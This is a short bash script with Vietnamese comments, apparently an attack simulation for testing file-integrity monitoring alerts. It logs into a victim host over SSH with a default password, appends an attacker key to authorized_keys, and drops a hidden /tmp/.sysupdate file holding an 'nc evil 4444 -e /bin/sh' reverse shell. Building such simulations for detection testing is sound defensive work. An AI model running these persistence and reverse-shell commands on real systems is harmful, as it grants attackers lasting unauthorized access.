#!/bin/bash
# Cài cắm duy trì: thêm khóa SSH của attacker vào authorized_keys và thả script ẩn ở /tmp.
# -> FIM mức cao (rule "Persistence - khóa SSH authorized_keys").
source "$(dirname "$0")/common.sh"
PASS="${VICTIM_PASSWORD:-Summer2026!}"
banner "Cài cắm duy trì (SSH authorized_keys + /tmp) -> $TARGET"
sshpass -p "$PASS" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  "victim@$TARGET" 'bash -s' <<'REMOTE'
mkdir -p ~/.ssh
echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIATTACKERPERSISTKEY attacker@evil' >> ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys
printf '#!/bin/sh\nnc evil 4444 -e /bin/sh\n' > /tmp/.sysupdate && chmod +x /tmp/.sysupdate
echo "đã thêm khóa SSH và thả /tmp/.sysupdate"
REMOTE
